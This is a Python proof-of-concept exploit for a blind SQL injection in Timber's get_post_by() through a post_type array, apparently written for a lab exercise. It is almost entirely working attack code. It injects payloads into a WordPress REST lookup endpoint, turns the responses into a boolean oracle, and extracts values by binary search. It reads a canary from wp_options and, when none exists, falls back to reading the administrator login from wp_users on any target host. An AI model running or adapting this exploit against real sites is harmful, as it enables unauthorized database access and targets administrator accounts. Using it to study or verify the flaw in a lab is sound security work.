#!/usr/bin/env python3
"""GHSA-mr6h-x8mx-qr45 - SQL injection in Timber::get_post_by() through a post_type array.

Timber 2.x before 2.5.3 escapes the post_type array into $post_type, but then
implodes the raw $args['post_type'] into the SQL IN() list of the title lookup:

    $post_type = \\esc_sql($args['post_type']);
    $post_type_in_string = "'" . \\implode("','", $args['post_type']) . "'";
    $sql .= " AND post_type IN ($post_type_in_string)";

A theme or plugin that forwards request data to post_type (for example
$_GET['type']) is therefore injectable: PHP turns ?type[]=... into an array and
the array element breaks out of the string literal. This script talks to such a
lookup endpoint:

    GET /?rest_route=/oneday/v1/find&title=<title>&type[]=<value>

and proves the bug by turning the endpoint into a boolean oracle and reading a
value from wp_options that the endpoint never returns.

Usage: python3 -I poc.py <host> <port>

Environment:
  LAB_KEY              expected canary value stored in wp_options (optional;
                       when set, the extracted value must match it)
  POC_ROUTE            REST route of the lookup endpoint (default oneday/v1/find)
  POC_CANARY_OPTION    wp_options.option_name holding the canary
                       (default oneday_secret_canary)
"""

import json
import os
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request

ROUTE = os.environ.get("POC_ROUTE", "oneday/v1/find")
CANARY_OPTION = os.environ.get("POC_CANARY_OPTION", "oneday_secret_canary")
EXPECTED = os.environ.get("LAB_KEY")
TIMEOUT = 20.0


class Unexpected(Exception):
    """The target did not answer the way the endpoint is supposed to."""


def http_get(host, port, title, post_type):
    params = [("rest_route", "/" + ROUTE.lstrip("/")), ("title", title)]
    for value in post_type:
        params.append(("type[]", value))
    url = "http://%s:%d/?%s" % (host, port, urllib.parse.urlencode(params))
    request = urllib.request.Request(url, method="GET", headers={"User-Agent": "oneday-poc/1.0"})
    try:
        with urllib.request.urlopen(request, timeout=TIMEOUT) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        raise Unexpected("HTTP %s from the lookup endpoint" % exc.code) from exc
    except (urllib.error.URLError, OSError) as exc:
        raise Unexpected("could not reach the lookup endpoint: %r" % (exc,)) from exc


def lookup(host, port, title, post_type):
    status, body = http_get(host, port, title, post_type)
    if status != 200:
        raise Unexpected("unexpected HTTP status %s" % status)
    try:
        data = json.loads(body)
    except ValueError as exc:
        raise Unexpected("response is not JSON: %r" % body[:160]) from exc
    if not isinstance(data, dict) or "found" not in data:
        raise Unexpected("response has no 'found' field: %r" % body[:160])
    return bool(data["found"])


def oracle(host, port, title, condition):
    """True when the injected SQL condition makes the title lookup return a post."""
    payload = "page') OR (%s) -- " % condition
    return lookup(host, port, title, [payload])


def find_int(host, port, title, expression, low, high):
    """Binary search the integer value of an SQL expression in [low, high]."""
    while low < high:
        middle = (low + high) // 2
        if oracle(host, port, title, "(%s) > %d" % (expression, middle)):
            low = middle + 1
        else:
            high = middle
    return low


def read_string(host, port, title, subquery):
    length = find_int(host, port, title, "LENGTH(%s)" % subquery, 0, 255)
    chars = []
    for position in range(1, length + 1):
        code = find_int(
            host, port, title,
            "ASCII(SUBSTRING(%s,%d,1))" % (subquery, position),
            0, 255,
        )
        if code == 0:
            raise Unexpected("extraction stopped at position %d" % position)
        chars.append(chr(code))
    return "".join(chars)


def main():
    if len(sys.argv) != 3:
        print("usage: python3 -I poc.py <host> <port>", file=sys.stderr)
        return 2
    host = sys.argv[1]
    try:
        port = int(sys.argv[2])
    except ValueError:
        print("error: port must be an integer", file=sys.stderr)
        return 2
    if not re.fullmatch(r"[A-Za-z0-9_]+", CANARY_OPTION):
        print("error: POC_CANARY_OPTION must be an option name", file=sys.stderr)
        return 2

    title = "OneDayNoSuchTitle-" + secrets.token_hex(6)

    try:
        # Control: a plain post_type array must not find a post with a random title.
        if lookup(host, port, title, ["page"]):
            raise Unexpected("control lookup returned a post for a nonexistent title")

        # Injection: page') OR ('1'='1 becomes post_type IN ('page') OR ('1'='1').
        if not lookup(host, port, title, ["page') OR ('1'='1"]):
            print("not vulnerable: post_type array was escaped in the SQL lookup")
            return 1

        # The injected expression must also be able to be false.
        if lookup(host, port, title, ["page') OR ('1'='2"]):
            raise Unexpected("injected false condition still returned a post")

        # Read a value from a table the endpoint never exposes.
        canary = "(SELECT option_value FROM wp_options WHERE option_name='%s')" % CANARY_OPTION
        length = find_int(host, port, title, "LENGTH(%s)" % canary, 0, 255)
        if length > 0:
            value = read_string(host, port, title, canary)
            if EXPECTED is not None and value != EXPECTED:
                raise Unexpected("extracted canary %r does not match LAB_KEY" % value)
            print("ONEDAY-PROOF: blind SQLi read wp_options.%s = %s" % (CANARY_OPTION, value))
            return 0

        # No canary on this site: fall back to the administrator login name.
        users = "(SELECT user_login FROM wp_users WHERE ID = 1)"
        length = find_int(host, port, title, "LENGTH(%s)" % users, 0, 64)
        if length == 0:
            raise Unexpected("blind SQLi did not read any value")
        value = read_string(host, port, title, users)
        print("ONEDAY-PROOF: blind SQLi read wp_users.user_login (ID=1) = %s" % value)
        return 0
    except Unexpected as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
